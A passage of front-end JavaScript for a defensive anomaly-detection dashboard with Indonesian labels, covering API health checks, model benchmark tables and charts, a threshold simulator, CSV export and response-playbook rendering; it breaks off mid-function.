    const txt = document.getElementById("sim-atomic-cli-preview")?.textContent || "";
    if (!txt) return;
    try {
      await navigator.clipboard.writeText(txt);
      showToast("Perintah Atomic Red Team disalin ke clipboard.", "success");
    } catch (_) {
      showToast("Salin manual perintah dari kotak kode.", "warn");
    }
  });

  syncAtomicCliUserOptions(true);
}

// ============================================================================
// 3. HEALTH & BENCHMARK BAB 4
// ============================================================================
async function fetchHealth() {
  const apiText = document.getElementById("status-api");
  const apiDot = document.getElementById("dot-api");
  const tgText = document.getElementById("status-tg");
  const tgDot = document.getElementById("dot-tg");

  try {
    const res = await fetch(`${API_BASE}/health`);
    const data = await res.json();
    window.__lastHealthData = data;
    syncSimEngineModeBadge();
    if (apiText) apiText.textContent = `API · ${data.version || "v3.0"} (${data.status || "ok"})`;
    if (apiDot) apiDot.style.background = "#10b981";

    if (data.telegram_configured) {
      if (tgText) tgText.textContent = "Telegram · Ready";
      if (tgDot) tgDot.style.background = "#2563eb";
    } else {
      if (tgText) tgText.textContent = "Telegram · Unconfigured";
      if (tgDot) tgDot.style.background = "#d97706";
    }
  } catch (e) {
    if (apiText) apiText.textContent = "API · Offline";
    if (apiDot) apiDot.style.background = "#dc2626";
    if (tgText) tgText.textContent = "Telegram · --";
    if (tgDot) tgDot.style.background = "#94a3b8";
  }
}

function populateBenchmarkTable(tbodyId, metricBlock) {
  const tbody = document.getElementById(tbodyId);
  if (!tbody || !metricBlock) return;

  const rows = [
    { key: "isolation_forest", label: "Isolation Forest (@78.5)", color: "#059669" },
    { key: "xgboost", label: "XGBoost (@50.0)", color: "#d97706" },
    { key: "hybrid_ensemble", label: "Hybrid Ensemble (@78.5)", color: "#2563eb" }
  ];

  tbody.innerHTML = "";
  rows.forEach(r => {
    const m = metricBlock[r.key];
    if (!m) return;
    const tr = document.createElement("tr");
    tr.innerHTML = `
      <td class="font-semibold" style="color:${r.color}">${escapeHtml(r.label)}</td>
      <td>${(m.precision * 100).toFixed(2)}%</td>
      <td>${(m.recall * 100).toFixed(2)}%</td>
      <td class="font-semibold text-slate-900">${(m.f1_score * 100).toFixed(2)}%</td>
      <td>${(m.fpr * 100).toFixed(2)}%</td>
      <td class="text-emerald-600 font-semibold">${Number(m.pr_auc).toFixed(4)}</td>
      <td class="text-slate-500">${m.TP}/${m.FP}/${m.FN}/${m.TN}</td>
    `;
    tbody.appendChild(tr);
  });
}

function exportActiveBenchmarkCsv() {
  if (!perWindowTestPredictions || perWindowTestPredictions.length === 0) {
    showToast("Belum ada data prediksi jendela uji untuk diekspor.", "warn");
    return;
  }
  const cols = [
    "window_start", "agent_id", "user_id", "profile_baseline",
    "scenario_id", "split_role", "is_anomaly",
    "s_if", "s_xgb", "s_ensemble", "detection_source"
  ];
  const esc = v => {
    const s = String(v ?? "");
    return /[",\n\r]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
  };
  const lines = [cols.join(",")];
  perWindowTestPredictions.forEach(r => {
    lines.push(cols.map(c => esc(r[c])).join(","));
  });
  const blob = new Blob([lines.join("\n")], { type: "text/csv;charset=utf-8;" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  const tag = activeBenchmarkOs === "linux" ? "linux_18f" : "windows_18f";
  a.href = url;
  a.download = `audit_${tag}_${perWindowTestPredictions.length}_uji.csv`;
  document.body.appendChild(a);
  a.click();
  a.remove();
  URL.revokeObjectURL(url);
}

function renderActiveBenchmark() {
  const data = cachedBenchmarkData;
  if (!data) return;

  const v3Map = data.v3_benchmarks || {};
  const availableKeys = ["linux", "windows_v3"].filter(k => Boolean(v3Map[k]));
  if (availableKeys.length === 0) {
    const tbody = document.getElementById("tbody-comparison");
    if (tbody) tbody.innerHTML = `<tr><td colspan="7" class="text-center text-amber-700 py-8">Artefak Linux 18F / Windows 18F belum tersedia di server.</td></tr>`;
    return;
  }
  if (!v3Map[activeBenchmarkOs]) {
    activeBenchmarkOs = availableKeys[0];
  }

  document.querySelectorAll(".bench-os-btn").forEach(btn => {
    const osKey = btn.getAttribute("data-bench-os");
    const hasData = Boolean(v3Map[osKey]);
    const isActive = osKey === activeBenchmarkOs;
    btn.disabled = !hasData;
    btn.className = isActive
      ? "bench-os-btn px-3 h-7 text-xs font-semibold rounded-md bg-white text-blue-700 shadow-sm"
      : `bench-os-btn px-3 h-7 text-xs font-medium rounded-md text-slate-600 hover:text-slate-900${hasData ? "" : " opacity-40 cursor-not-allowed"}`;
  });

  const activePack = v3Map[activeBenchmarkOs];
  const label = activeBenchmarkOs === "linux" ? "Linux 18F" : "Windows 18F";
  const metrics = activePack.metrics || {};
  const scope = metrics.evaluation_scope || {};
  const overall = metrics.overall_test_comparison || {};
  const knownABC = metrics.known_scenarios_abc_comparison || {};
  const zeroDayD = metrics.zero_day_scenario_d_comparison || {};
  const gw = metrics.optimal_grid_search_weights || {};
  const ew = activePack.ensemble_weights || {};

  const nNorm = Number(scope.test_normal_windows ?? 0);
  const nKnown = Number(scope.test_known_anomaly_windows ?? 0);
  const nZd = Number(scope.test_zero_day_windows_scenario_d ?? 0);
  const nTotal = Number(scope.total_unseen_test_windows ?? (nNorm + nKnown + nZd));

  const titleEl = document.getElementById("bench-main-title");
  if (titleEl) titleEl.textContent = `Perbandingan Model — ${label}`;
  const subEl = document.getElementById("bench-main-sub");
  if (subEl) subEl.textContent = `${nTotal} jendela uji unseen (${nNorm} normal + ${nKnown} serangan dikenal A/B/C + ${nZd} zero-day hold-out D).`;
  const csvBtn = document.getElementById("btn-export-test-csv");
  if (csvBtn) csvBtn.textContent = `Unduh Audit CSV (${nTotal} Uji)`;
  const knownTitle = document.getElementById("bench-known-title");
  if (knownTitle) knownTitle.textContent = `Skenario Serangan Dikenal (A, B, C vs ${nNorm} Normal)`;
  const knownSub = document.getElementById("bench-known-sub");
  if (knownSub) knownSub.textContent = `${nKnown} jendela serangan dengan pola yang dikenal saat pelatihan (${label}).`;
  const zdTitle = document.getElementById("bench-zd-title");
  if (zdTitle) zdTitle.textContent = `Zero-Day Hold-Out (Skenario D vs ${nNorm} Normal)`;
  const zdSub = document.getElementById("bench-zd-sub");
  if (zdSub) zdSub.textContent = `${nZd} jendela serangan novel yang 100% diisolasi dari pelatihan XGBoost (${label}).`;

  if (overall.hybrid_ensemble && overall.hybrid_ensemble.pr_auc !== undefined) {
    const kpiPr = document.getElementById("kpi-prauc");
    if (kpiPr) kpiPr.textContent = Number(overall.hybrid_ensemble.pr_auc).toFixed(4);
    const kpiHint = document.getElementById("kpi-prauc-hint");
    if (kpiHint) kpiHint.textContent = `${label} · ${nTotal} jendela uji unseen`;
  }

  const gwEl = document.getElementById("badge-grid-weights");
  if (gwEl) {
    const w1 = gw.w1 ?? ew.w1_known_xgb ?? 0.85;
    const w2 = gw.w2 ?? ew.w2_novel_if ?? 0.75;
    const wcMax = ew.w_convergent_max ?? 0.75;
    const wcMin = ew.w_convergent_min ?? 0.25;
    gwEl.textContent = `5-Gate: Conv=${wcMax}/${wcMin} · w1=${w1} · w2=${w2} · @78.5`;
  }

  populateBenchmarkTable("tbody-comparison", overall);
  populateBenchmarkTable("tbody-known-abc", knownABC);
  populateBenchmarkTable("tbody-zeroday-d", zeroDayD);

  cachedComparisonOverall = overall;
  perWindowTestPredictions = metrics.per_window_test_predictions || [];
  updateDynamicThresholdSimulator();

  const benchView = document.getElementById("view-benchmark");
  if (benchView && !benchView.classList.contains("hidden")) {
    renderComparisonChart(overall);
  }
}

async function fetchModelsComparison() {
  try {
    const res = await apiFetch(`${API_BASE}/models/comparison`);
    if (!res.ok) throw new Error(`HTTP ${res.status}`);
    const data = await res.json();
    cachedBenchmarkData = data;

    const v3Badge = document.getElementById("bench-v3-status-badge");
    if (v3Badge) {
      const v3 = data.dual_pipeline_v3 || {};
      const linReady = Boolean(v3.linux?.ready);
      const winReady = Boolean(v3.windows_v3?.ready);
      if (linReady && winReady) {
        v3Badge.className = "mono text-[10.5px] px-2.5 py-0.5 rounded-full bg-emerald-50 border border-emerald-200 text-emerald-700 font-semibold";
        v3Badge.textContent = "18F Dual-Pipeline: AKTIF (Linux + Windows)";
      } else if (linReady || winReady) {
        v3Badge.className = "mono text-[10.5px] px-2.5 py-0.5 rounded-full bg-blue-50 border border-blue-200 text-blue-700 font-semibold";
        v3Badge.textContent = `18F Dual-Pipeline: ${linReady ? "Linux" : "Windows"} Aktif`;
      } else {
        v3Badge.className = "mono text-[10.5px] px-2.5 py-0.5 rounded-full bg-amber-50 border border-amber-200 text-amber-800 font-medium";
        v3Badge.textContent = "18F: Menunggu Artefak Colab (Cold-Start Guard Aktif)";
      }
    }

    renderActiveBenchmark();
    benchmarkLoaded = true;
  } catch (e) {
    console.error("Failed loading model comparison:", e);
    const tbody = document.getElementById("tbody-comparison");
    if (tbody && !benchmarkLoaded) {
      tbody.innerHTML = `<tr><td colspan="7" class="text-center text-red-600 py-8">Gagal memuat data benchmark dari ${escapeHtml(API_BASE)}/models/comparison (${escapeHtml(e.message)}). Pastikan Backend :8000 aktif lalu tekan Muat Ulang.</td></tr>`;
    }
  }
}

function renderComparisonChart(overall) {
  const canvas = document.getElementById("comparisonChart");
  const benchView = document.getElementById("view-benchmark");
  if (!canvas || !overall || (benchView && benchView.classList.contains("hidden"))) return;

  const mIF = overall.isolation_forest || {};
  const mXGB = overall.xgboost || {};
  const mENS = overall.hybrid_ensemble || {};

  const labels = ["Precision (%)", "Recall (%)", "F1-Score (%)", "PR-AUC (x100)"];
  const dsIF = [(mIF.precision || 0) * 100, (mIF.recall || 0) * 100, (mIF.f1_score || 0) * 100, (mIF.pr_auc || 0) * 100];
  const dsXGB = [(mXGB.precision || 0) * 100, (mXGB.recall || 0) * 100, (mXGB.f1_score || 0) * 100, (mXGB.pr_auc || 0) * 100];
  const dsENS = [(mENS.precision || 0) * 100, (mENS.recall || 0) * 100, (mENS.f1_score || 0) * 100, (mENS.pr_auc || 0) * 100];

  if (comparisonChartInstance) {
    if (comparisonChartInstance.width === 0 || comparisonChartInstance.height === 0) {
      comparisonChartInstance.destroy();
      comparisonChartInstance = null;
    } else {
      comparisonChartInstance.data.datasets[0].data = dsIF;
      comparisonChartInstance.data.datasets[1].data = dsXGB;
      comparisonChartInstance.data.datasets[2].data = dsENS;
      comparisonChartInstance.update("none");
      comparisonChartInstance.resize();
      return;
    }
  }

  const ctx = canvas.getContext("2d");
  const ct = getChartTheme();
  comparisonChartInstance = new Chart(ctx, {
    type: "bar",
    data: {
      labels,
      datasets: [
        { label: "Isolation Forest", data: dsIF, backgroundColor: "#10b981", borderRadius: 6 },
        { label: "XGBoost", data: dsXGB, backgroundColor: "#f59e0b", borderRadius: 6 },
        { label: "Hybrid Ensemble", data: dsENS, backgroundColor: ct.ensColor, borderRadius: 6 }
      ]
    },
    options: {
      responsive: true,
      maintainAspectRatio: false,
      animation: false,
      plugins: {
        legend: { labels: { color: ct.legendColor, font: { size: 12 }, usePointStyle: true, pointStyle: "circle", boxWidth: 7, boxHeight: 7, padding: 16 } },
        tooltip: {
          backgroundColor: ct.tooltipBg,
          borderColor: ct.tooltipBorder,
          borderWidth: 1,
          padding: 12,
          cornerRadius: 10,
          titleColor: ct.tooltipTitle,
          bodyColor: ct.tooltipBody
        }
      },
      scales: {
        x: { ticks: { color: ct.tickColor, font: { size: 11.5 } }, grid: { color: ct.gridMinor } },
        y: { min: 0, max: 105, ticks: { color: ct.tickColor, font: { size: 11.5 } }, grid: { color: ct.gridMajor } }
      }
    }
  });
}

function updateDynamicThresholdSimulator() {
  const slider = document.getElementById("threshold-slider");
  const valLabel = document.getElementById("threshold-value-label");
  const modelSel = document.getElementById("sim-bench-model");
  if (!slider || !valLabel) return;

  const th = parseFloat(slider.value || "78.5");
  const scoreKey = modelSel ? modelSel.value : "s_ensemble";
  valLabel.textContent = th.toFixed(1);

  document.querySelectorAll(".th-preset-btn").forEach(btn => {
    const pVal = parseFloat(btn.getAttribute("data-th"));
    btn.classList.toggle("btn-primary", Math.abs(pVal - th) < 0.05);
  });

  if (!perWindowTestPredictions || perWindowTestPredictions.length === 0) return;

  let tp = 0, fp = 0, fn = 0, tn = 0;
  perWindowTestPredictions.forEach(row => {
    const gt = Number(row.is_anomaly) === 1;
    const score = Number(row[scoreKey] ?? 0);
    const pred = score >= th;
    if (pred && gt) tp++;
    else if (pred && !gt) fp++;
    else if (!pred && gt) fn++;
    else tn++;
  });

  const prec = tp + fp > 0 ? tp / (tp + fp) : 0;
  const rec = tp + fn > 0 ? tp / (tp + fn) : 0;
  const f1 = prec + rec > 0 ? (2 * prec * rec) / (prec + rec) : 0;
  const fpr = fp + tn > 0 ? fp / (fp + tn) : 0;

  document.getElementById("sim-prec").textContent = `${(prec * 100).toFixed(2)}%`;
  document.getElementById("sim-rec").textContent = `${(rec * 100).toFixed(2)}%`;
  document.getElementById("sim-f1").textContent = `${(f1 * 100).toFixed(2)}%`;
  document.getElementById("sim-fpr").textContent = `${(fpr * 100).toFixed(2)}%`;
  document.getElementById("cm-tp").textContent = String(tp);
  document.getElementById("cm-fp").textContent = String(fp);
  document.getElementById("cm-fn").textContent = String(fn);
  document.getElementById("cm-tn").textContent = String(tn);

  const noteEl = document.getElementById("sim-tradeoff-note");
  if (noteEl) {
    noteEl.innerHTML =
      `Menangkap <strong>${tp}/${tp + fn}</strong> serangan aktual dengan <strong>${fp}</strong> false alarm dari ${fp + tn} jendela normal ` +
      `(Precision <strong>${(prec * 100).toFixed(1)}%</strong> vs Recall <strong>${(rec * 100).toFixed(1)}%</strong>).`;
  }
}

// ============================================================================
// 4. GRAFIK TIMELINE & SEVERITY DONUT (ZERO-RESTART HOVER)
// ============================================================================
function buildModelButtonStyles() {
  document.querySelectorAll(".model-btn").forEach(b => {
    const m = b.getAttribute("data-model");
    b.className = m === activeModelFilter
      ? "model-btn active px-3.5 h-8 text-xs rounded-lg"
      : "model-btn px-3.5 h-8 text-xs rounded-lg";
  });
}

function computeDbKpiCounts() {
  if (!Array.isArray(currentDbCountsSummary) || currentDbCountsSummary.length === 0) return null;
  const rawQuery = (document.getElementById("event-search")?.value || "").trim();
  // Untuk filter pencarian teks bebas atau quick-filter triase, tetap hitung dari baris termuat
  if (rawQuery || (activeTriageQuickFilter && activeTriageQuickFilter !== "ALL")) return null;
  const agentFilter = document.getElementById("filter-agent")?.value || "ALL";
  const userFilter = document.getElementById("filter-user")?.value || "ALL";
  const sevFilter = document.getElementById("forensic-sev-filter")?.value || "ALL";
  const hideSeed = !runtimeUiPrefs.show_seed_events && agentFilter === "ALL";

  let total = 0;
  let escalated = 0;
  let seedWin = 0;
  let seedEsc = 0;
  for (const row of currentDbCountsSummary) {
    const aid = row.agent_id || "WIN-SIM-VM01";
    const isSeed = Number(row.is_seed || 0) === 1 || aid === "WIN-SIM-VM01";
    if (hideSeed && isSeed) continue;
    if (agentFilter !== "ALL" && aid !== agentFilter) continue;
    if (userFilter !== "ALL" && row.user_id !== userFilter) continue;
    const sev = String(row.severity_level || "NORMAL").toUpperCase();
    if (sevFilter && sevFilter !== "ALL") {
      if (sevFilter === "ESCALATED") {
        if (sev !== "WARNING" && sev !== "CRITICAL") continue;
      } else if (sev !== sevFilter) {
        continue;
      }
    }
    const cnt = Number(row.cnt || 0);
    total += cnt;
    if (isSeed) seedWin += cnt;
    if (sev === "WARNING" || sev === "CRITICAL") {
      escalated += cnt;
      if (isSeed) seedEsc += cnt;
    }
  }
  return { total, escalated, seedWin, seedEsc };
}

function applyAllFiltersAndRedraw(forceCharts = false) {
  syncSeverityChip();
  const baseItems = getBaseFilteredItems();
  const filteredItems = getFilteredItems();

  const isSeedItem = it =>
    Number(it.is_baseline_seed || 0) === 1 || (it.agent_id || it.host_assigned) === "WIN-SIM-VM01";
  const dbKpi = computeDbKpiCounts();
  const totalWinCnt = dbKpi ? dbKpi.total : filteredItems.length;
  const escalatedItems = filteredItems.filter(
    it => it.severity_level === "WARNING" || it.severity_level === "CRITICAL"
  );
  const totalEscCnt = dbKpi ? dbKpi.escalated : escalatedItems.length;
  const seedWinCnt = dbKpi ? dbKpi.seedWin : filteredItems.filter(isSeedItem).length;
  const seedEscCnt = dbKpi ? dbKpi.seedEsc : escalatedItems.filter(isSeedItem).length;

  document.getElementById("kpi-windows").textContent = totalWinCnt;
  document.getElementById("kpi-alerts").textContent = totalEscCnt;

  const winHint = document.getElementById("kpi-windows")?.closest(".kpi-card")?.querySelector(".stat-hint");
  if (winHint) {
    const windowCapNote = dbKpi && totalWinCnt > filteredItems.length
      ? ` · grafik ${filteredItems.length} terbaru`
      : "";
    winHint.textContent = seedWinCnt > 0
      ? `Termasuk ${seedWinCnt} data seed simulator (WIN-SIM-VM01)${windowCapNote}`
      : `Jendela aktivitas agent nyata terpantau${windowCapNote}`;
  }
  const alertHint = document.getElementById("kpi-alerts")?.closest(".kpi-card")?.querySelector(".stat-hint");
  if (alertHint) {
    alertHint.textContent = seedEscCnt > 0
      ? `Termasuk ${seedEscCnt} peringatan seed WIN-SIM-VM01 (≥ 78.5)`
      : "Level Warning & Critical (≥ 78.5)";
  }
  const activeSearchQuery = (document.getElementById("event-search")?.value || "").trim();
  const escHint = document.getElementById("kpi-escalated")?.closest(".kpi-card")?.querySelector(".stat-hint");
  if (escHint) {
    escHint.textContent = activeSearchQuery
      ? "Status terkini akun (tidak disaring kata kunci)"
      : "Entitas memerlukan investigasi";
  }

  updateTimelineChart(filteredItems, forceCharts);
  // Severity chart & ringkasan antrean triage mengikuti baseItems agar sinkron dengan Data Seed / Filter Agent / User / Search
  updateSeverityChart(baseItems, forceCharts);
  updateTriageSummaryBar(computeClientTriageSummary(baseItems));
  renderDashboardSearchResults(filteredItems);
  renderForensicsTable();
  renderUsersAndAlerts();
}

function updateTimelineChart(items, forceUpdate = false) {
  const canvas = document.getElementById("timelineChart");
  if (!canvas) return;

  const sig = JSON.stringify({
    m: activeModelFilter,
    sev: document.getElementById("forensic-sev-filter")?.value || "ALL",
    len: items.length,
    digest: items
      .map(it => `${it.evaluation_id}:${it.ensemble_risk_score}:${it.if_risk_score}:${it.xgb_risk_score}:${it.severity_level}`)
      .join("|"),
  });

  if (!forceUpdate && timelineChartInstance && sig === lastTimelineSig) {
    return;
  }
  lastTimelineSig = sig;

  const labels = items.map((it, idx) => {
    const ts = formatCompactTime(it.window_start);
    return ts ? `${ts} · ${it.user_id}` : `#${idx + 1} ${it.user_id}`;
  });
  const ensData = items.map(it => it.ensemble_risk_score);
  const ifData = items.map(it => it.if_risk_score);
  const xgbData = items.map(it => it.xgb_risk_score);

  const lineP90 = items.map(() => 65.0);
  const lineP95 = items.map(() => 78.5);
  const lineP99 = items.map(() => 91.2);

  const showEns = activeModelFilter === "all" || activeModelFilter === "ensemble";
  const showIF = activeModelFilter === "all" || activeModelFilter === "iforest";
  const showXGB = activeModelFilter === "all" || activeModelFilter === "xgboost";

  const pointColors = items.map(it => {
    if (it.severity_level === "CRITICAL") return "#ef4444";
    if (it.severity_level === "WARNING") return "#f97316";
    if (it.severity_level === "NOTICE") return "#f59e0b";
    return "#2563eb";
  });

  if (timelineChartInstance) {
    const ch = timelineChartInstance;
    ch.data.labels = labels;
    ch.data.datasets[0].data = ensData;
    ch.data.datasets[0].hidden = !showEns;
    ch.data.datasets[0].pointBackgroundColor = pointColors;

    ch.data.datasets[1].data = ifData;
    ch.data.datasets[1].hidden = !showIF;

    ch.data.datasets[2].data = xgbData;
    ch.data.datasets[2].hidden = !showXGB;

    ch.data.datasets[3].data = lineP90;
    ch.data.datasets[4].data = lineP95;
    ch.data.datasets[5].data = lineP99;

    ch.update("none");
    return;
  }

  const ctx = canvas.getContext("2d");
  const ct = getChartTheme();
  timelineChartInstance = new Chart(ctx, {
    type: "line",
    data: {
      labels,
      datasets: [
        {
          label: "Hybrid Ensemble",
          data: ensData,
          hidden: !showEns,
          borderColor: ct.ensColor,
          backgroundColor: ct.ensBg,
          pointBackgroundColor: pointColors,
          pointBorderColor: ct.pointBorder,
          pointBorderWidth: 1.5,
          pointRadius: 4,
          pointHoverRadius: 6.5,
          borderWidth: 2.2,
          tension: 0.25,
          fill: true
        },
        {
          label: "Isolation Forest",
          data: ifData,
          hidden: !showIF,
          borderColor: "#10b981",
          borderWidth: 1.6,
          pointRadius: 2,
          pointHoverRadius: 5,
          tension: 0.25,
          fill: false
        },
        {
          label: "XGBoost",
          data: xgbData,
          hidden: !showXGB,
          borderColor: "#f59e0b",
          borderWidth: 1.6,
          pointRadius: 2,
          pointHoverRadius: 5,
          tension: 0.25,
          fill: false
        },
        {
          label: "Notice (65.0)",
          data: lineP90,
          borderColor: "rgba(217, 119, 6, 0.45)",
          borderDash: [4, 4],
          borderWidth: 1.2,
          pointRadius: 0,
          pointHoverRadius: 0,
          fill: false
        },
        {
          label: "Warning (78.5)",
          data: lineP95,
          borderColor: "rgba(234, 88, 12, 0.6)",
          borderDash: [5, 4],
          borderWidth: 1.3,
          pointRadius: 0,
          pointHoverRadius: 0,
          fill: false
        },
        {
          label: "Critical (91.2)",
          data: lineP99,
          borderColor: "rgba(220, 38, 38, 0.65)",
          borderDash: [3, 3],
          borderWidth: 1.3,
          pointRadius: 0,
          pointHoverRadius: 0,
          fill: false
        }
      ]
    },
    options: {
      responsive: true,
      maintainAspectRatio: false,
      animation: false,
      interaction: { mode: "index", intersect: false },
      onClick: (_evt, elements) => {
        if (elements && elements.length > 0) {
          const idx = elements[0].index;
          const filtered = getFilteredItems();
          const item = filtered[idx];
          if (item) openFlyout(item);
        }
      },
      plugins: {
        legend: {
          labels: { color: ct.legendColor, font: { size: 12 }, usePointStyle: true, pointStyle: "circle", boxWidth: 7, boxHeight: 7, padding: 16 }
        },
        tooltip: {
          backgroundColor: ct.tooltipBg,
          borderColor: ct.tooltipBorder,
          borderWidth: 1,
          padding: 12,
          cornerRadius: 10,
          titleColor: ct.tooltipTitle,
          bodyColor: ct.tooltipBody,
          callbacks: {
            afterBody: ctxArr => {
              const idx = ctxArr[0]?.dataIndex;
              const filtered = getFilteredItems();
              const it = filtered[idx];
              if (!it) return "";
              return [
                `Risiko : ${it.severity_level}`,
                `Sumber : ${it.detection_source}`,
                `Waktu  : ${formatFullTime(it.window_start)}`
              ];
            }
          }
        }
      },
      scales: {
        x: {
          ticks: { color: ct.tickColor, font: { size: 11 }, maxTicksLimit: 10, maxRotation: 0 },
          grid: { color: ct.gridMinor }
        },
        y: {
          min: 0,
          max: 102,
          ticks: { color: ct.tickColor, font: { size: 11.5 } },
          grid: { color: ct.gridMajor }
        }
      }
    }
  });
}

function updateSeverityChart(items, forceUpdate = false) {
  const canvas = document.getElementById("severityChart");
  if (!canvas) return;

  const counts = { NORMAL: 0, NOTICE: 0, WARNING: 0, CRITICAL: 0 };
  items.forEach(it => {
    const k = it.severity_level || "NORMAL";
    if (counts[k] !== undefined) counts[k] += 1;
  });

  const dataArr = [counts.NORMAL, counts.NOTICE, counts.WARNING, counts.CRITICAL];
  const sig = dataArr.join(",");
  if (!forceUpdate && severityChartInstance && sig === lastSeveritySig) {
    return;
  }
  lastSeveritySig = sig;

  if (severityChartInstance) {
    severityChartInstance.data.datasets[0].data = dataArr;
    severityChartInstance.update("none");
    return;
  }

  const ctx = canvas.getContext("2d");
  const ct = getChartTheme();
  severityChartInstance = new Chart(ctx, {
    type: "doughnut",
    data: {
      labels: ["Normal (<65)", "Notice (65–78.5)", "Warning (78.5–91.2)", "Critical (>=91.2)"],
      datasets: [
        {
          data: dataArr,
          backgroundColor: ["#10b981", "#f59e0b", "#f97316", "#ef4444"],
          borderColor: ct.donutBorder,
          borderWidth: 3
        }
      ]
    },
    options: {
      responsive: true,
      maintainAspectRatio: false,
      animation: false,
      cutout: "66%",
      onClick: (_evt, elements) => {
        if (!elements || elements.length === 0) return;
        const idx = elements[0].index;
        const targetSev = SEVERITY_ORDER[idx];
        const sel = document.getElementById("forensic-sev-filter");
        if (!sel || !targetSev) return;
        sel.value = sel.value === targetSev ? "ALL" : targetSev;
        applyAllFiltersAndRedraw(true);
      },
      plugins: {
        legend: {
          position: "bottom",
          labels: { color: ct.legendColor, font: { size: 12 }, usePointStyle: true, pointStyle: "circle", boxWidth: 7, boxHeight: 7, padding: 16 }
        },
        tooltip: {
          backgroundColor: ct.tooltipBg,
          borderColor: ct.tooltipBorder,
          borderWidth: 1,
          padding: 12,
          cornerRadius: 10,
          titleColor: ct.tooltipTitle,
          bodyColor: ct.tooltipBody
        }
      }
    }
  });
}

// ============================================================================
// 5. FLYOUT DOCUMENT DETAILS & TABEL EVENTS (DISCOVER)
// ============================================================================
function renderFlyoutPlaybook(playbook) {
  const pbBox = document.getElementById("insp-playbook-box");
  const pbTitle = document.getElementById("insp-pb-title");
  const pbMode = document.getElementById("insp-pb-mode");
  const pbPhases = document.getElementById("insp-pb-phases");
  if (!pbBox || !pbPhases) return;

  if (!playbook || !playbook.phases) {
    pbBox.classList.add("hidden");
    pbPhases.innerHTML = "";
    return;
  }

  if (pbTitle) pbTitle.textContent = playbook.title || "Saran Tindakan Respons";
  if (pbMode) pbMode.textContent = playbook.execution_mode || "HITL Only (remote_commands=0)";

  const phases = playbook.phases || {};
  const triage = Array.isArray(phases.triage_verification) ? phases.triage_verification : [];
  const contain = phases.containment_out_of_band || {};
  const cmds = Array.isArray(contain.commands) ? contain.commands : [];
  const recovery = Array.isArray(phases.evidence_and_recovery) ? phases.evidence_and_recovery : [];

  pbPhases.innerHTML = "";

  const addPhaseBlock = (badgeTxt, badgeCls, heading, itemsList) => {
    if (!itemsList || itemsList.length === 0) return;
    const card = document.createElement("div");
    card.className = "p-3 rounded-xl bg-white border border-slate-200 space-y-1.5";
    const hdr = document.createElement("div");
    hdr.className = "flex items-center gap-2";
    hdr.innerHTML = `<span class="mono text-[10px] px-2 py-0.5 rounded-full font-semibold ${badgeCls}">${escapeHtml(badgeTxt)}</span><span class="font-semibold text-slate-800">${escapeHtml(heading)}</span>`;
    card.appendChild(hdr);
    const ul = document.createElement("ul");
    ul.className = "list-disc pl-4 space-y-1 text-slate-600 leading-relaxed";
    itemsList.forEach(t => {
      const li = document.createElement("li");
      li.textContent = String(t);
      ul.appendChild(li);
    });
    card.appendChild(ul);
    pbPhases.appendChild(card);
  };

  addPhaseBlock("TAHAP 1", "bg-blue-50 text-blue-700 border border-blue-200", "Verifikasi Cepat (Triage)", triage);

  if (contain.applicable && (contain.summary || cmds.length > 0)) {
    const cCard = document.createElement("div");
    cCard.className = "p-3 rounded-xl bg-amber-50/60 border border-amber-200 space-y-2";
    const hdr = document.createElement("div");
    hdr.className = "flex items-center gap-2";
    hdr.innerHTML = `<span class="mono text-[10px] px-2 py-0.5 rounded-full font-semibold bg-amber-100 text-amber-800 border border-amber-300">TAHAP 2</span><span class="font-semibold text-slate-900">Kontainmen Out-of-Band (Manual Eksekusi Analis)</span>`;
    cCard.appendChild(hdr);
    if (contain.summary) {
      const p = document.createElement("p");
      p.className = "text-slate-700 leading-relaxed";
      p.textContent = String(contain.summary);
      cCard.appendChild(p);
    }
    cmds.forEach(c => {
      const row = document.createElement("div");
      row.className = "flex flex-col sm:flex-row sm:items-center justify-between gap-2 bg-white border border-amber-200/80 rounded-lg p-2";
      const left = document.createElement("div");
      left.className = "min-w-0 flex-1";
      left.innerHTML = `<div class="text-[11px] font-medium text-slate-500">${escapeHtml(c.label || "Perintah")}</div><code class="mono text-[11px] text-slate-800 break-all">${escapeHtml(c.command || "")}</code>`;
      const copyBtn = document.createElement("button");
      copyBtn.type = "button";
      copyBtn.className = "btn btn-sm shrink-0";
      copyBtn.textContent = "Salin";
      copyBtn.addEventListener("click", async () => {
        try {
          await navigator.clipboard.writeText(String(c.command || ""));
          showToast("Perintah kontainmen disalin ke clipboard.", "info");
        } catch {
          showToast("Salin manual perintah dari kotak kode.", "warn");
        }
      });
      row.appendChild(left);
      row.appendChild(copyBtn);
      cCard.appendChild(row);
    });
    pbPhases.appendChild(cCard);
  }

  addPhaseBlock("TAHAP 3", "bg-emerald-50 text-emerald-700 border border-emerald-200", "Preservasi Bukti & Pemulihan", recovery);
  pbBox.classList.remove("hidden");
}

function formatInlineAiMarkdown(rawLine) {
  let s = escapeHtml(String(rawLine || ""));
  // Rapikan double backslash pada path registry/file Windows (mis. HKU\\S-1-5... -> HKU\S-1-5...)
  s = s.replace(/`([^`]+)`/g, (_, code) => {
    const cleanCode = code.replace(/\\\\/g, "\\");
    return `<code class="mono text-[11px] px-1 py-0.5 rounded bg-slate-100 border border-slate-200 text-slate-800 break-all">${cleanCode}</code>`;
  });
  s = s.replace(/\*\*([^*]+)\*\*/g, '<strong class="font-semibold text-slate-900">$1</strong>');
  return s;
}

function renderAiInvestigationHtml(rawText) {
  const lines = String(rawText || "").replace(/\r\n/g, "\n").split("\n");
  const blocks = [];
  let checklistItems = [];

  const flushChecklist = () => {
    if (!checklistItems.length) return;
    blocks.push(
      `<ol class="space-y-1.5 pl-0 list-none">${checklistItems.map((txt, idx) =>
        `<li class="flex items-start gap-2">` +
          `<span class="mono text-[10px] font-bold w-4 h-4 rounded bg-slate-100 border border-slate-300 text-slate-600 flex items-center justify-center shrink-0 mt-0.5">${idx + 1}</span>` +
          `<span class="min-w-0 flex-1">${formatInlineAiMarkdown(txt)}</span>` +
        `</li>`
      ).join("")}</ol>`
    );
    checklistItems = [];
  };

  for (const raw of lines) {
    const line = raw.trim();
    if (!line) {
      flushChecklist();
      continue;
    }
    const modeMatch = line.match(/^Mode:\s*(.+)$/i);
    if (modeMatch) {
      flushChecklist();
      blocks.push(`<div class="mono text-[10.5px] text-slate-500 pb-1 border-b border-slate-100">${escapeHtml(modeMatch[1])}</div>`);
      continue;
    }
    const numMatch = line.match(/^\d+[.)]\s+(.+)$/);
    if (numMatch) {
